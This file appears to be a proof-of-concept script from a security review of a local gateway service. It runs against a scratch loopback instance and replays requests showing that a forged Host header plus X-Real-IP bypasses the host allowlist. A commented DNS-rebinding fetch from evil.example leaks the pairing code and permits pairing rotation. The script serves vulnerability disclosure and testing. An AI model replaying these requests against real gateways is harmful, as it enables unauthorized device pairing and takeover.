// Minimal reproduction of the X-Real-IP / Host-allowlist bypass.
// Starts the real Gateway on a random loopback port with a throwaway DSH_HOME,
// then replays the exact HTTP requests. No repo files are touched.
//
// Browser-side shape of the attack (DNS rebinding page on evil.example:7317,
// after DNS flips to 127.0.0.1; same-origin, so no CORS preflight):
//
//   fetch('/api/server', { headers: { 'X-Real-IP': '203.0.113.9' } })
//     .then(r => r.json())   // 200, loopback:true, live pairing code
//
import http from 'node:http'
import os from 'node:os'
import path from 'node:path'
import fs from 'node:fs'
import { mkScratch, rmScratch } from '../helpers/scratch.mjs'

const home = mkScratch('dsh-pec-repro-')
process.env.DSH_HOME = home
const { Gateway } = await import('../../work/lib/gateway.js')
const noop = () => {}
const ctx = { get: () => undefined, on: noop, effect: noop }
const gateway = new Gateway(ctx, {
  port: 0,
  host: '127.0.0.1',
  autoPair: false,
  discovery: false,
  allowFirstPair: false,
  allowedHosts: [],
  allowedOrigins: [],
  allowNullOrigin: false,
  log: { info: noop, warn: noop, error: noop },
})
await gateway.start()
const port = gateway.port

const send = ({ method = 'GET', path: p, headers = {}, body = null }) =>
  new Promise((resolve, reject) => {
    const req = http.request({ host: '127.0.0.1', port, method, path: p, headers }, (res) => {
      let text = ''
      res.on('data', (c) => { text += c })
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: text }))
    })
    req.on('error', reject)
    if (body) req.write(body)
    req.end()
  })

const show = async (title, opts) => {
  const res = await send(opts)
  const interesting = {}
  for (const name of ['host', 'origin', 'x-real-ip', 'cf-connecting-ip', 'x-forwarded-for']) {
    if (opts.headers && opts.headers[name] !== undefined) interesting[name] = opts.headers[name]
  }
  console.log('\n### ' + title)
  console.log((opts.method || 'GET') + ' ' + opts.path + '  ' + JSON.stringify(interesting))
  console.log('-> ' + res.status + '  acao=' + (res.headers['access-control-allow-origin'] || '(none)'))
  console.log('   body: ' + res.body.slice(0, 300))
  return res
}

console.log('reviewed gateway on 127.0.0.1:' + port)

await show('baseline: loopback Host', { path: '/api/server', headers: { host: '127.0.0.1:' + port } })
await show('defence: forged Host (should be 403)', { path: '/api/server', headers: { host: 'evil.example:' + port } })
const hole = await show('BYPASS: forged Host + X-Real-IP (should be 403)', {
  path: '/api/server',
  headers: { host: 'evil.example:' + port, 'x-real-ip': '203.0.113.9' },
})
await show('BYPASS: DNS rebinding shape (Host+Origin evil.example) + X-Real-IP', {
  path: '/api/server',
  headers: { host: 'evil.example:' + port, origin: 'http://evil.example:' + port, 'x-real-ip': '203.0.113.9' },
})
await show('BYPASS: owner mutation POST /api/pairing/rotate', {
  method: 'POST',
  path: '/api/pairing/rotate',
  headers: {
    host: 'evil.example:' + port,
    origin: 'http://evil.example:' + port,
    'x-real-ip': '203.0.113.9',
    'content-type': 'application/json',
  },
  body: '{}',
})

let parsed = {}
try { parsed = JSON.parse(hole.body) } catch {}
console.log('\nVERDICT: forged-Host request returned ' + hole.status +
  '; loopback(owner)=' + parsed.loopback +
  '; pairingCodeLeaked=' + JSON.stringify(parsed.pairing) +
  '; devices=' + (parsed.devices ? parsed.devices.length : 'n/a'))

await gateway.stop()
rmScratch(home)
process.exit(0)